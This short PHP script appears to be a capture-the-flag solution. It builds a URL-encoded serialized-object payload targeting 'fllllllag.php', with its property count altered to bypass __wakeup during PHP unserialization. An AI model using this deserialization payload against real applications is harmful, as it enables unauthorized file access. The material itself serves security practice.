<?php 
    class X {
        public $x = 'fllllllag.php';
    }

    $a = new X();
    echo serialize($a);
    echo "\n";
    echo urlencode('O:1:"X":2:{s:1:"x";s:13:"fllllllag.php";}');
?>